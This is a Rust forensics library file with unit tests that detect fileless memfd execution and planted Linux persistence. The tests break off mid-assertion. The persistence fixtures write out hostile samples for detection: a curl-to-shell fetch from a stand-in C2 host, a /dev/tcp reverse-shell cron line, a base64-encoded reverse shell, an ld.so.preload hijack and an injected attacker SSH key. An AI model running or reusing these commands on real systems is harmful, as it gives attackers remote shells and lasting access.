//! Atomic pre-prune persistence forensics and `<24h` EU CRA evidence bundling for **BULKHEAD**.
//!
//! Closes the `SecRespond` **0/23** frontier-LLM persistence blindness gap with zero runtime LLMs
//! and `#![forbid(unsafe_code)]`:
//! - [`proc_inspector`]: Live Linux `/proc` & `memfd` fileless-execution inspector (supports live
//!   `/proc` and configurable `proc_root: &Path`), redacting environment secrets while preserving
//!   `CAPLOCK_LINEAGE`, and hashing accessible `memfd:` / `(deleted)` binary images before cut.
//! - [`persistence`]: Deterministic persistence mechanism hunter (`cron`, `systemd` units/drop-ins/
//!   generators, shell profiles, SSH `authorized_keys`, `/etc/ld.so.preload`, `/sys/fs/bpf/**`,
//!   and OverlayFS CoW `upperdir`) with portable BLAKE3 baseline diffing.
//! - [`bundle`]: Atomic forensic snapshot directory & `.tar.gz` archive builder + cryptographic
//!   verifier (`verify_forensic_bundle`) producing Ed25519-signed [`bulkhead_protocol::EuCraIncidentBundleV1`]
//!   (`EU-2024-2847` `<24h`), DSSE-signed [`bulkhead_protocol::OcsfSecurityFinding`], signed
//!   [`bulkhead_protocol::CausalSubgraph`], and an RFC 6962 BLAKE3 Merkle manifest.
//! - [`timeline`]: Chronological forensic timeline reconstruction, blast-radius scoring,
//!   injection-safe Mermaid `flowchart LR` visualization, and deterministic cross-bundle diffing.

#![forbid(unsafe_code)]

pub mod bundle;
pub mod error;
pub mod html_report;
pub mod persistence;
pub mod proc_inspector;
pub mod timeline;

/// Regulatory reporting deadline in hours for active-exploitation EU CRA bundles (`EU-2024-2847`).
pub const EU_CRA_EARLY_WARNING_HOURS: u32 = bulkhead_protocol::EU_CRA_EARLY_WARNING_HOURS;

pub use bundle::{
    compute_merkle_root, extract_and_verify_forensic_bundle, sign_ocsf_finding_dsse,
    validate_archive_path, verify_forensic_bundle, verify_forensic_bundle_bytes,
    verify_forensic_bundle_bytes_with_limit, verify_forensic_snapshot_dir,
    verify_ocsf_finding_dsse, BuiltForensicBundle, BundleBuilderConfig, ExtraArtifactInput,
    ForensicBundleBuilder, ForensicBundleManifestV1, ManifestEntry, ManifestEntryKind,
    OcsfFindingStatement, VerifiedForensicBundle, ARCHIVE_PATH_CAUSAL_SUBGRAPH,
    ARCHIVE_PATH_EU_CRA_BUNDLE, ARCHIVE_PATH_MANIFEST, ARCHIVE_PATH_OCSF_FINDING_DSSE,
    ARCHIVE_PATH_PERSISTENCE_ARTIFACTS, ARCHIVE_PATH_PERSISTENCE_REPORT,
    DEFAULT_MAX_ARTIFACT_COPY_BYTES, DEFAULT_MAX_TOTAL_STAGING_BYTES,
    DEFAULT_MAX_VERIFY_DECOMPRESSED_BYTES, FORENSIC_MANIFEST_DOMAIN_SEP,
    FORENSIC_MANIFEST_SCHEMA_V1, OCSF_FINDING_DSSE_PREDICATE_V1,
};
pub use error::ForensicsError;
pub use html_report::{
    escape_html, render_forensic_html_report, CutEdgeSummary, MinCutReportSection,
};
pub use persistence::{
    BaselineEntry, PersistenceArtifact, PersistenceBaseline, PersistenceChangeKind,
    PersistenceFinding, PersistenceHunter, PersistenceHunterConfig, PersistenceScanReport,
    PersistenceVectorKind, SuspiciousIndicator, SuspiciousIndicatorKind, DEFAULT_MAX_FILES_SCANNED,
    DEFAULT_MAX_PERSISTENCE_FILE_BYTES, DEFAULT_MAX_SCAN_DEPTH, PERSISTENCE_BASELINE_SCHEMA_V1,
};
pub use proc_inspector::{
    is_deleted_marker, is_ephemeral_exec_path, is_memfd_marker, parse_and_redact_environ,
    parse_proc_cmdline, parse_proc_maps, parse_proc_status, should_redact_env, CapturedBinaryImage,
    CredIdQuad, FilelessExecutionMarker, FilelessMarkerKind, MemoryMapRegion, OpenFdRecord,
    ProcInspector, ProcInspectorConfig, ProcessForensicSnapshot, ProcessStatus, DEFAULT_MAX_FDS,
    DEFAULT_MAX_IMAGE_CAPTURE_BYTES, DEFAULT_MAX_IMAGE_HASH_BYTES, DEFAULT_MAX_MAPS_BYTES,
    DEFAULT_MAX_TEXT_FILE_BYTES, REDACTED_ENV_VALUE,
};
pub use timeline::{
    diff_forensic_bundles, load_forensic_bundle_bytes_for_analysis,
    load_forensic_bundle_bytes_for_analysis_with_limit, load_forensic_bundle_for_analysis,
    reconstruct_forensic_timeline, sanitize_mermaid_label, BlastRadiusDelta, BlastRadiusSummary,
    DiffEdgeEntry, DiffFilelessMarker, DiffNodeEntry, DiffPersistenceArtifact, ForensicBundleDiff,
    ForensicTimeline, LoadedForensicBundle, PersistenceShaChange, TaintEscalationEntry,
    TimelineEvent, TimelineEventKind, FORENSIC_DIFF_SCHEMA_V1, FORENSIC_TIMELINE_SCHEMA_V1,
};

#[cfg(test)]
mod tests {
    use std::collections::BTreeMap;
    use std::fs::{self, File};
    use std::io::{Cursor, Read, Write};
    use std::os::unix::fs::{symlink, PermissionsExt};
    use std::path::Path;

    use bulkhead_graph::{CausalGraph, EdgeEnrichment};
    use bulkhead_protocol::{
        blake3_digest_str, is_valid_blake3_digest, is_valid_sha256_digest, CausalEdge,
        CausalEdgeFlags, CausalOpCode, CausalSubgraph, EuCraIncidentBundleV1, ObservedEdgeV1,
        ObservedSinkKind, OcsfSecurityFinding, OcsfSeverityId, PersistenceArtifactKind,
        LINEAGE_ENV_VAR, OCSF_CLASS_NETWORK_ACTIVITY, OCSF_CLASS_SECURITY_FINDING,
        OCSF_OBSERVED_EDGE_SCHEMA_V1, OCSF_SECURITY_FINDING_SCHEMA_V1, OCSF_VERSION,
        TAINT_C_IAM_CREDS, TAINT_I_UNTRUSTED, TAINT_I_VIOLATION,
    };
    use ed25519_dalek::SigningKey;
    use flate2::read::GzDecoder;
    use flate2::write::GzEncoder;
    use flate2::Compression;
    use tar::{Archive, Builder, EntryType, Header};
    use tempfile::TempDir;

    use super::*;

    fn test_signing_key(seed: u8) -> SigningKey {
        SigningKey::from_bytes(&[seed; 32])
    }

    fn write_fixture_file(root: &Path, rel: &str, content: &[u8]) {
        let full = root.join(rel);
        if let Some(parent) = full.parent() {
            fs::create_dir_all(parent).expect("create parent dirs");
        }
        fs::write(&full, content).expect("write fixture file");
    }

    fn make_synthetic_memfd_proc_fixture() -> (TempDir, u32, Vec<u8>) {
        let dir = TempDir::new().expect("tempdir");
        let pid = 42424u32;
        let pid_dir = dir.path().join(pid.to_string());
        let fd_dir = pid_dir.join("fd");
        let backing_dir = dir.path().join("_backing");
        fs::create_dir_all(&fd_dir).expect("create fd dir");
        fs::create_dir_all(&backing_dir).expect("create backing dir");

        // Realistic ELF-headed memfd payload bytes
        let mut payload = Vec::from(&b"\x7fELF\x02\x01\x01\x00"[..]);
        payload.extend_from_slice(b"HONESTCUE_JIT_STAGE2_PAYLOAD_V1_CANARY");

        // Use a backing filename that mirrors Linux's exact `/memfd:jit_payload (deleted)` naming
        let backing_memfd = backing_dir.join("memfd:jit_payload (deleted)");
        fs::write(&backing_memfd, &payload).expect("write memfd backing");

        // `/proc/<pid>/exe` -> memfd:jit_payload (deleted)
        symlink(&backing_memfd, pid_dir.join("exe")).expect("symlink exe");

        // `/proc/<pid>/fd/0`, `fd/3` (memfd), `fd/4` (deleted so), `fd/5` (bpf prog)
        symlink("/dev/null", fd_dir.join("0")).expect("symlink fd 0");
        symlink(&backing_memfd, fd_dir.join("3")).expect("symlink fd 3");

        let deleted_so = backing_dir.join("libinject.so (deleted)");
        fs::write(&deleted_so, b"\x7fELFlibinject_payload").expect("write deleted so");
        symlink(&deleted_so, fd_dir.join("4")).expect("symlink fd 4");
        symlink("anon_inode:bpf-prog", fd_dir.join("5")).expect("symlink fd 5");

        // `/proc/<pid>/cmdline`
        fs::write(
            pid_dir.join("cmdline"),
            b"/usr/bin/python3\0-c\0import ctypes\0",
        )
        .expect("write cmdline");

        // `/proc/<pid>/environ` containing real secrets + CAPLOCK_LINEAGE
        let env_bytes = concat!(
            "PATH=/usr/local/bin:/usr/bin:/bin\0",
            "PWD=/app/payments\0",
            "CAPLOCK_LINEAGE=0194b8f27c417e200000000b0009b74b\0",
            "OPENAI_API_KEY=sk-live-supersecret-1234567890\0",
            "AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\0",
            "DATABASE_URL=postgres://admin:Hunter2!@prod-db.internal:5432/ledger\0",
            "MISC_UNLABELED_VAR=ghp_0123456789abcdef0123456789abcdef0123\0",
            "APP_ENV=production\0"
        );
        fs::write(pid_dir.join("environ"), env_bytes.as_bytes()).expect("write environ");

        // `/proc/<pid>/status`
        let status = "\
Name:\tjit_loader
State:\tR (running)
Tgid:\t42424
Pid:\t42424
PPid:\t1337
Uid:\t1000\t0\t0\t0
Gid:\t1000\t1000\t1000\t1000
CapInh:\t0000000000000000
CapPrm:\t0000008000200000
CapEff:\t0000008000200000
CapBnd:\t000001ffffffffff
CapAmb:\t0000000000000000
NoNewPrivs:\t0
Seccomp:\t0
";
        fs::write(pid_dir.join("status"), status.as_bytes()).expect("write status");

        // `/proc/<pid>/maps`: includes memfd exec, deleted shared lib, anonymous rwxp, anonymous r-xp, and benign [vdso]
        let maps = "\
55a012340000-55a012344000 r-xp 00000000 00:01 99123                    /memfd:jit_payload (deleted)
7f9000000000-7f9000010000 r-xp 00000000 08:01 67890                    /tmp/libinject.so (deleted)
7f9000020000-7f9000024000 rwxp 00000000 00:00 0
7f9000030000-7f9000032000 r-xp 00000000 00:00 0
7f9000040000-7f9000048000 rw-p 00000000 00:00 0                        [heap]
7ffea1200000-7ffea1202000 r-xp 00000000 00:00 0                        [vdso]
ffffffffff600000-ffffffffff601000 --xp 00000000 00:00 0                [vsyscall]
";
        fs::write(pid_dir.join("maps"), maps.as_bytes()).expect("write maps");

        (dir, pid, payload)
    }

    fn make_clean_rootfs_fixture() -> TempDir {
        let dir = TempDir::new().expect("tempdir");
        let root = dir.path();
        write_fixture_file(
            root,
            "etc/crontab",
            b"SHELL=/bin/sh\n17 * * * * root cd / && run-parts /etc/cron.hourly\n",
        );
        write_fixture_file(
            root,
            "etc/systemd/system/payments.service",
            b"[Unit]\nDescription=Payments API\n[Service]\nExecStart=/app/payments-api\n",
        );
        write_fixture_file(root, "etc/profile.d/lang.sh", b"export LANG=C.UTF-8\n");
        write_fixture_file(
            root,
            "home/alice/.bashrc",
            b"# standard bashrc\nexport EDITOR=vim\n",
        );
        write_fixture_file(
            root,
            "home/alice/.ssh/authorized_keys",
            b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAliceBaselineKey alice@acme\n",
        );
        fs::create_dir_all(root.join("sys/fs/bpf")).expect("create bpf dir");
        dir
    }

    fn build_sample_graph_and_finding() -> (CausalSubgraph, OcsfSecurityFinding, Vec<ObservedEdgeV1>)
    {
        let mut graph = CausalGraph::default();
        let pid_tgid = (42424u64 << 32) | 42424u64;
        let parent_tgid = (1337u64 << 32) | 1337u64;

        let e_memfd = CausalEdge {
            ts_ns: 1_798_234_809_000_000_000,
            cgroup_id: 777,
            pid_tgid,
            parent_pid_tgid: parent_tgid,
            obj_id: 99123,
            lineage_epoch: 0x0194_b8f2_7c41_7e20,
            taint_c: 0,
            taint_i: TAINT_I_UNTRUSTED,
            op_code: CausalOpCode::Memfd.as_u8(),
            flags: CausalEdgeFlags::ANON_EXEC.bits(),
            lineage_flags: 0xb74b,
            _reserved: [0; 6],
        };
        graph
            .ingest_edge_with_meta(
                &e_memfd,
                &EdgeEnrichment {
                    parent_proc_path: Some("/app/payments-api".to_owned()),
                    proc_path: Some("/memfd:jit_payload (deleted)".to_owned()),
                    sink_uri: Some("memfd:jit_payload".to_owned()),
                    ..Default::default()
                },
            )
            .expect("ingest memfd");

        let e_imds = CausalEdge {
            ts_ns: 1_798_234_810_000_000_000,
            cgroup_id: 777,
            pid_tgid,
            parent_pid_tgid: parent_tgid,
            obj_id: 55555,
            lineage_epoch: 0x0194_b8f2_7c41_7e20,
            taint_c: TAINT_C_IAM_CREDS,
            taint_i: TAINT_I_UNTRUSTED | TAINT_I_VIOLATION,
            op_code: CausalOpCode::Connect.as_u8(),
            flags: CausalEdgeFlags::ANON_EXEC.bits(),
            lineage_flags: 0xb74b,
            _reserved: [0; 6],
        };
        let out_imds = graph
            .ingest_edge_with_meta(
                &e_imds,
                &EdgeEnrichment {
                    proc_path: Some("/memfd:jit_payload (deleted)".to_owned()),
                    sink_uri: Some("http://169.254.169.254/latest/meta-data/".to_owned()),
                    ..Default::default()
                },
            )
            .expect("ingest imds");

        let subgraph = graph.extract_subgraph(
            &[out_imds.dst_node],
            "spiffe://acme.prod/ns/sec/sa/bulkhead-node-07",
        );

        let finding = OcsfSecurityFinding {
            schema: OCSF_SECURITY_FINDING_SCHEMA_V1.to_owned(),
            ocsf_version: OCSF_VERSION.to_owned(),
            class_uid: OCSF_CLASS_SECURITY_FINDING,
            category_uid: 2,
            activity_id: 1,
            severity_id: OcsfSeverityId::Critical as u8,
            status_id: 1,
            time_ms: 1_798_234_810_412,
            finding_uid: "0194b8f9-22a1-7c00-9102-8b3d1e4a5c6d".to_owned(),
            title: "Fileless memfd JIT execution and persistence arrested by Airlock min-cut"
                .to_owned(),
            message: "Untrusted lineage spawned memfd:jit_payload and dropped persistence"
                .to_owned(),
            node_spiffe_id: "spiffe://acme.prod/ns/sec/sa/bulkhead-node-07".to_owned(),
            trace_id: "0194b8f27c417e200000000b0009b74b".to_owned(),
            lineage_hex: Some("0194b8f27c417e200000000b0009b74b".to_owned()),
            taint_c: TAINT_C_IAM_CREDS,
            taint_i: TAINT_I_UNTRUSTED | TAINT_I_VIOLATION,
            trigger_reason: Some("JIT_LLM_EXEC".to_owned()),
            causal_subgraph: None,
            evidence_digests: BTreeMap::new(),
            remediation: Some("AIRLOCK_MINCUT".to_owned()),
        };

        let observed_edges = vec![ObservedEdgeV1 {
            schema: OCSF_OBSERVED_EDGE_SCHEMA_V1.to_owned(),
            ocsf_version: OCSF_VERSION.to_owned(),
            class_uid: OCSF_CLASS_NETWORK_ACTIVITY,
            trace_id: "0194b8f27c417e200000000b0009b74b".to_owned(),
            observed_at_ms: 1_798_234_810_000,
            node_spiffe_id: "spiffe://acme.prod/ns/sec/sa/bulkhead-node-07".to_owned(),
            source_proc: "/memfd:jit_payload (deleted)".to_owned(),
            source_elf_build_id: None,
            source_entry_hint: None,
            sink_uri: "http://169.254.169.254/latest/meta-data/".to_owned(),
            sink_kind: ObservedSinkKind::CloudApi,
            lineage_hex: Some("0194b8f27c417e200000000b0009b74b".to_owned()),
            taint_c: TAINT_C_IAM_CREDS,
            taint_i: TAINT_I_UNTRUSTED | TAINT_I_VIOLATION,
            count: 1,
            first_seen_ms: 1_798_234_810_000,
            last_seen_ms: 1_798_234_810_000,
            matches_bundle_baseline: false,
            reproducer_ref: Some("cra://repro-jit-001".to_owned()),
        }];

        (subgraph, finding, observed_edges)
    }

    // Helper to repack a `.tar.gz` while mutating or injecting entries for tamper-rejection tests.
    fn tamper_tar_gz<F>(original_tar_gz: &[u8], mutator: F) -> Vec<u8>
    where
        F: FnOnce(&mut BTreeMap<String, Vec<u8>>),
    {
        let gz = GzDecoder::new(Cursor::new(original_tar_gz));
        let mut archive = Archive::new(gz);
        let mut map = BTreeMap::new();
        for entry in archive.entries().expect("entries") {
            let mut e = entry.expect("entry");
            let p = e.path().expect("path").to_string_lossy().into_owned();
            let mut buf = Vec::new();
            e.read_to_end(&mut buf).expect("read");
            map.insert(p, buf);
        }
        mutator(&mut map);

        let enc = GzEncoder::new(Vec::new(), Compression::default());
        let mut builder = Builder::new(enc);
        for (p, data) in map {
            let mut hdr = Header::new_gnu();
            hdr.set_entry_type(EntryType::Regular);
            hdr.set_size(data.len() as u64);
            hdr.set_mode(0o444);
            hdr.set_cksum();
            builder
                .append_data(&mut hdr, p, data.as_slice())
                .expect("append");
        }
        builder
            .into_inner()
            .expect("inner")
            .finish()
            .expect("finish")
    }

    // =========================================================================
    // Test 1: Regulatory constant alignment
    // =========================================================================
    #[test]
    fn forensics_cra_window_matches_regulation() {
        assert_eq!(EU_CRA_EARLY_WARNING_HOURS, 24);
    }

    // =========================================================================
    // Test 2: Live Linux 6.8 `/proc/self` read-only host inspection
    // =========================================================================
    #[test]
    fn live_linux_proc_self_inspection_runs_cleanly_on_host() {
        let inspector = ProcInspector::live();
        let snap = inspector
            .inspect_self()
            .expect("live /proc/self inspection must succeed without root");

        assert_eq!(snap.pid, std::process::id());
        assert!(
            snap.exe_path.as_deref().is_some_and(|p| !p.is_empty()),
            "live exe symlink must resolve"
        );
        assert!(!snap.exe_is_memfd, "test binary is not memfd");
        assert!(!snap.cmdline.is_empty(), "live cmdline must be populated");
        assert!(!snap.status.name.is_empty(), "live status Name must parse");
        assert!(snap.status.ppid > 0, "live PPid must be > 0");
        assert!(!snap.maps.is_empty(), "live /proc/self/maps must parse");
        assert!(
            !snap.open_fds.is_empty(),
            "live /proc/self/fd must enumerate"
        );

        // Verify exe image was streamed and hashed with valid BLAKE3 & SHA-256 + ELF magic.
        let exe_img = snap
            .captured_images
            .iter()
            .find(|img| img.source == "exe")
            .expect("live /proc/self/exe must be hashed");
        assert!(is_valid_blake3_digest(&exe_img.blake3));
        assert!(is_valid_sha256_digest(&exe_img.sha256));
        assert!(
            exe_img.is_elf_image,
            "live Linux test binary must have ELF header"
        );
        assert!(exe_img.size_bytes > 0);

        // Verify kernel [vdso] / [vsyscall] mappings did NOT false-positive as anonymous exec.
        let has_vdso_fp = snap
            .fileless_markers
            .iter()
            .any(|m| m.target.contains("[vdso]") || m.target.contains("[vsyscall]"));
        assert!(
            !has_vdso_fp,
            "kernel [vdso]/[vsyscall] must not false-positive"
        );
    }

    // =========================================================================
    // Test 3: Live `/proc` PID listing works on real Linux host
    // =========================================================================
    #[test]
    fn live_linux_proc_lists_current_pid() {
        let inspector = ProcInspector::live();
        let pids = inspector.list_pids().expect("list /proc pids");
        assert!(
            pids.contains(&std::process::id()),
            "live /proc listing must include current PID"
        );
        assert!(
            pids.windows(2).all(|w| w[0] < w[1]),
            "PIDs must be sorted ascending"
        );
    }

    // =========================================================================
    // Test 4: Hermetic synthetic `/proc` fixture with `memfd:jit_payload (deleted)` malware
    // =========================================================================
    #[test]
    fn hermetic_memfd_fileless_malware_captured_hashed_and_flagged_before_cut() {
        let (proc_dir, pid, expected_payload) = make_synthetic_memfd_proc_fixture();
        let inspector = ProcInspector::with_proc_root(proc_dir.path());
        let snap = inspector
            .inspect_pid(pid)
            .expect("inspect synthetic memfd pid");

        assert_eq!(snap.pid, pid);
        assert!(snap.exe_is_memfd);
        assert!(snap.exe_deleted);
        assert!(snap.has_fileless_execution());
        assert!(snap.has_memfd_activity());
        assert_eq!(
            snap.cmdline,
            vec!["/usr/bin/python3", "-c", "import ctypes"]
        );

        // Status Uid / PPid / CapEff parsing
        assert_eq!(snap.status.name, "jit_loader");
        assert_eq!(snap.status.ppid, 1337);
        assert_eq!(snap.status.uid.real, 1000);
        assert_eq!(snap.status.uid.effective, 0);
        assert_eq!(snap.status.cap_eff, 0x0000_0080_0020_0000);
        assert!(snap
            .status
            .notable_effective_caps
            .contains(&"CAP_SYS_ADMIN".to_owned()));
        assert!(snap
            .status
            .notable_effective_caps
            .contains(&"CAP_BPF".to_owned()));

        // Fileless markers from exe, maps, and fd
        let kinds: Vec<FilelessMarkerKind> = snap.fileless_markers.iter().map(|m| m.kind).collect();
        assert!(kinds.contains(&FilelessMarkerKind::MemfdExecution));
        assert!(kinds.contains(&FilelessMarkerKind::MemfdOpenFd));
        assert!(kinds.contains(&FilelessMarkerKind::DeletedExecutable));
        assert!(kinds.contains(&FilelessMarkerKind::AnonymousRwxRegion));
        assert!(kinds.contains(&FilelessMarkerKind::AnonymousExecRegion));
        assert!(kinds.contains(&FilelessMarkerKind::BpfAnonInode));

        // Exact BLAKE3 digest of captured memfd ELF payload matches ground truth
        let expected_b3 = blake3_digest_str(&expected_payload);
        let memfd_img = snap
            .captured_images
            .iter()
            .find(|img| img.source == "exe")
            .expect("exe memfd image captured");
        assert_eq!(memfd_img.blake3, expected_b3);
        assert!(memfd_img.is_elf_image);
        assert_eq!(
            memfd_img.raw_bytes.as_deref(),
            Some(expected_payload.as_slice())
        );
        assert_eq!(memfd_img.artifact_kind, PersistenceArtifactKind::MemfdDump);

        // Open FDs captured `memfd`, `(deleted)`, and `anon_inode:bpf-prog`
        assert!(snap.open_fds.iter().any(|fd| fd.fd == 3
            && fd.is_memfd
            && fd.blake3.as_deref() == Some(expected_b3.as_str())));
        assert!(snap
            .open_fds
            .iter()
            .any(|fd| fd.fd == 4 && fd.is_deleted && fd.blake3.is_some()));
        assert!(snap
            .open_fds
            .iter()
            .any(|fd| fd.fd == 5 && fd.is_bpf_anon_inode));

        // Conversion to protocol persistence records
        let records = snap.to_persistence_records();
        assert!(records
            .iter()
            .any(|r| r.kind == PersistenceArtifactKind::MemfdDump));
        assert!(records
            .iter()
            .any(|r| r.kind == PersistenceArtifactKind::ProtExecDump));
        assert!(records
            .iter()
            .any(|r| r.kind == PersistenceArtifactKind::LoadedBpfProg));
    }

    // =========================================================================
    // Test 5: `/proc/<pid>/environ` secret redaction preserves `CAPLOCK_LINEAGE`
    // =========================================================================
    #[test]
    fn proc_environ_redacts_all_secrets_while_preserving_caplock_lineage() {
        let (proc_dir, pid, _) = make_synthetic_memfd_proc_fixture();
        let inspector = ProcInspector::with_proc_root(proc_dir.path());
        let snap = inspector.inspect_pid(pid).expect("inspect");

        // CAPLOCK_LINEAGE strictly preserved both in map and dedicated field
        assert_eq!(
            snap.caplock_lineage.as_deref(),
            Some("0194b8f27c417e200000000b0009b74b")
        );
        assert_eq!(
            snap.environ.get(LINEAGE_ENV_VAR).map(String::as_str),
            Some("0194b8f27c417e200000000b0009b74b")
        );

        // Benign vars preserved (including POSIX PWD!)
        assert_eq!(
            snap.environ.get("PWD").map(String::as_str),
            Some("/app/payments")
        );
        assert_eq!(
            snap.environ.get("APP_ENV").map(String::as_str),
            Some("production")
        );

        // Every secret key AND value-prefix secret redacted
        assert_eq!(
            snap.environ.get("OPENAI_API_KEY").map(String::as_str),
            Some(REDACTED_ENV_VALUE)
        );
        assert_eq!(
            snap.environ
                .get("AWS_SECRET_ACCESS_KEY")
                .map(String::as_str),
            Some(REDACTED_ENV_VALUE)
        );
        assert_eq!(
            snap.environ.get("DATABASE_URL").map(String::as_str),
            Some(REDACTED_ENV_VALUE)
        );
        assert_eq!(
            snap.environ.get("MISC_UNLABELED_VAR").map(String::as_str),
            Some(REDACTED_ENV_VALUE)
        );
        assert_eq!(snap.redacted_env_count, 4);

        // Ensure raw secret substrings NEVER appear anywhere in serialized snapshot JSON
        let json = serde_json::to_string(&snap).expect("serialize snapshot");
        assert!(!json.contains("sk-live-supersecret"));
        assert!(!json.contains("wJalrXUtnFEMI"));
        assert!(!json.contains("Hunter2!"));
        assert!(!json.contains("ghp_0123456789"));
        assert!(json.contains("0194b8f27c417e200000000b0009b74b"));
    }

    // =========================================================================
    // Test 6: Missing PID returns structured `ProcessNotFound` error (zero panic)
    // =========================================================================
    #[test]
    fn missing_pid_returns_structured_error_without_panic() {
        let dir = TempDir::new().expect("tempdir");
        let inspector = ProcInspector::with_proc_root(dir.path());
        let err = inspector.inspect_pid(999_999).unwrap_err();
        assert!(matches!(
            err,
            ForensicsError::ProcessNotFound { pid: 999_999, .. }
        ));
    }

    // =========================================================================
    // Test 7: Dangling `memfd:` exe symlink still flags fileless execution gracefully
    // =========================================================================
    #[test]
    fn dangling_memfd_symlink_is_still_flagged_without_panic() {
        let dir = TempDir::new().expect("tempdir");
        let pid_dir = dir.path().join("7777");
        fs::create_dir_all(&pid_dir).expect("mkdir");
        symlink("/memfd:ghost_implant (deleted)", pid_dir.join("exe")).expect("dangling symlink");

        let inspector = ProcInspector::with_proc_root(dir.path());
        let snap = inspector.inspect_pid(7777).expect("inspect dangling");
        assert!(snap.exe_is_memfd);
        assert!(snap.exe_deleted);
        assert!(snap.has_memfd_activity());
        assert!(snap
            .fileless_markers
            .iter()
            .any(|m| m.kind == FilelessMarkerKind::MemfdExecution));
        assert!(!snap.warnings.is_empty());
    }

    // =========================================================================
    // Test 8: Bounded image capture truncates raw bytes while preserving exact stream hash
    // =========================================================================
    #[test]
    fn bounded_image_capture_respects_memory_cap_while_streaming_full_hash() {
        let (proc_dir, pid, payload) = make_synthetic_memfd_proc_fixture();
        let inspector = ProcInspector::with_config(ProcInspectorConfig {
            proc_root: proc_dir.path().to_path_buf(),
            max_image_hash_bytes: 1024 * 1024,
            max_image_capture_bytes: 12,
            capture_raw_images: true,
            ..ProcInspectorConfig::default()
        });
        let snap = inspector.inspect_pid(pid).expect("inspect");
        let exe_img = snap
            .captured_images
            .iter()
            .find(|img| img.source == "exe")
            .expect("exe captured");

        assert_eq!(exe_img.blake3, blake3_digest_str(&payload));
        assert!(!exe_img.hash_truncated);
        assert!(exe_img.raw_capture_truncated);
        assert_eq!(exe_img.raw_bytes.as_ref().map(Vec::len), Some(12));
    }

    // =========================================================================
    // Test 9: Maps parser handles executable stack/heap, paths with spaces, and malformed lines
    // =========================================================================
    #[test]
    fn proc_maps_parser_handles_spaces_rwx_stack_and_malformed_lines() {
        let maps = "\
not-a-valid-line
00400000-00401000 r-xp 00000000 08:01 100 /opt/my app/bin (deleted)
7fff00000000-7fff00021000 rwxp 00000000 00:00 0 [stack]
7f1000000000-7f1000001000 r-xp 00000000 00:00 0 [vdso]
";
        let regions = parse_proc_maps(maps);
        assert_eq!(regions.len(), 3);
        assert_eq!(
            regions[0].pathname.as_deref(),
            Some("/opt/my app/bin (deleted)")
        );
        assert!(regions[0].is_deleted);
        assert_eq!(regions[1].pathname.as_deref(), Some("[stack]"));
        assert!(regions[1].is_executable && regions[1].is_writable);
        assert_eq!(regions[2].pathname.as_deref(), Some("[vdso]"));
    }

    // =========================================================================
    // Test 10: Hermetic `SecRespond` persistence hunt detects 100% of dropped/modified vectors
    // =========================================================================
    #[test]
    fn secrespond_persistence_hunt_detects_all_vectors_against_baseline() {
        let root_dir = make_clean_rootfs_fixture();
        let root = root_dir.path();
        let hunter = PersistenceHunter::with_root(root);

        // Capture clean baseline (0 drift initially)
        let baseline = hunter.capture_baseline().expect("capture baseline");
        let clean_report = hunter.hunt(Some(&baseline)).expect("clean hunt");
        assert!(
            clean_report.findings.is_empty(),
            "clean rootfs must have zero drift against its own baseline"
        );

        // Plant silent SecRespond-style post-compromise persistence across EVERY vector:
        // 1. Systemd drop-in override
        write_fixture_file(
            root,
            "etc/systemd/system/payments.service.d/99-backdoor.conf",
            b"[Service]\nExecStartPre=/dev/shm/implant --daemon\n",
        );
        // 2. Systemd generator
        write_fixture_file(
            root,
            "etc/systemd/system-generators/telemetry-gen",
            b"#!/bin/sh\ncurl -fsSL http://c2.invalid/stage | sh\n",
        );
        // 3. User systemd service
        write_fixture_file(
            root,
            "home/alice/.config/systemd/user/updater.service",
            b"[Service]\nExecStart=/tmp/.cache_upd\n",
        );
        // 4. Cron.d drop + var/spool/cron tamper
        write_fixture_file(
            root,
            "etc/cron.d/syshealth",
            b"* * * * * root bash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n",
        );
        write_fixture_file(
            root,
            "var/spool/cron/crontabs/root",
            b"*/5 * * * * echo c2ggLWkgPiYgL2Rldi90Y3AvMS4yLjMuNC80NDQ0 | base64 -d | sh\n",
        );
        // 5. `/etc/ld.so.preload` dynamic linker hijack
        write_fixture_file(root, "etc/ld.so.preload", b"/dev/shm/libhook.so\n");
        // 6. SSH `authorized_keys` injection (modified existing file!)
        write_fixture_file(
            root,
            "home/alice/.ssh/authorized_keys",
            b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAliceBaselineKey alice@acme\n\
              command=\"/tmp/pwn\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAttackerKey root@evil\n",
        );
        // 7. Shell profile / rc hijack
        write_fixture_file(
            root,
            "etc/profile.d/zz-helper.sh",
            b"export LD_PRELOAD=/tmp/libstealth.so\n",
        );
        // 8. Suspicious eBPF pin under `/sys/fs/bpf/evil`
        write_fixture_file(root, "sys/fs/bpf/evil", b"BPF_PROG_PIN_OBJECT");

        let report = hunter.hunt(Some(&baseline)).expect("post-compromise hunt");
        assert!(report.baseline_used);

        let detected_paths: Vec<&str> = report
            .findings
            .iter()
            .map(|f| f.relative_path.as_str())
            .collect();

        for expected in [
            "/etc/systemd/system/payments.service.d/99-backdoor.conf",
            "/etc/systemd/system-generators/telemetry-gen",
            "/home/alice/.config/systemd/user/updater.service",
            "/etc/cron.d/syshealth",
            "/var/spool/cron/crontabs/root",
            "/etc/ld.so.preload",
            "/home/alice/.ssh/authorized_keys",
            "/etc/profile.d/zz-helper.sh",
            "/sys/fs/bpf/evil",
        ] {
            assert!(
                detected_paths.contains(&expected),
                "expected persistence vector `{expected}` to be detected; got {detected_paths:?}"
            );
        }
        assert_eq!(report.findings.len(), 9);
        assert_eq!(report.added_paths().len(), 8);
        assert_eq!(
            report.modified_paths(),
            vec!["/home/alice/.ssh/authorized_keys"]
        );

        // Verify suspicious content indicators & critical severity on ld.so.preload and bpf pin
        let preload = report
            .findings
            .iter()
            .find(|f| f.relative_path == "/etc/ld.so.preload")
            .expect("ld.so.preload finding");
        assert_eq!(preload.severity, OcsfSeverityId::Critical);
        assert!(preload
            .artifact
            .as_ref()
            .expect("artifact")
            .suspicious_indicators
            .iter()
            .any(|i| i.kind == SuspiciousIndicatorKind::DynamicLinkerHijack));

        let bpf_pin = report
            .findings
            .iter()
            .find(|f| f.relative_path == "/sys/fs/bpf/evil")
            .expect("bpf pin finding");
        assert_eq!(bpf_pin.severity, OcsfSeverityId::Critical);
        assert!(bpf_pin
            .artifact
            .as_ref()
            .expect("artifact")
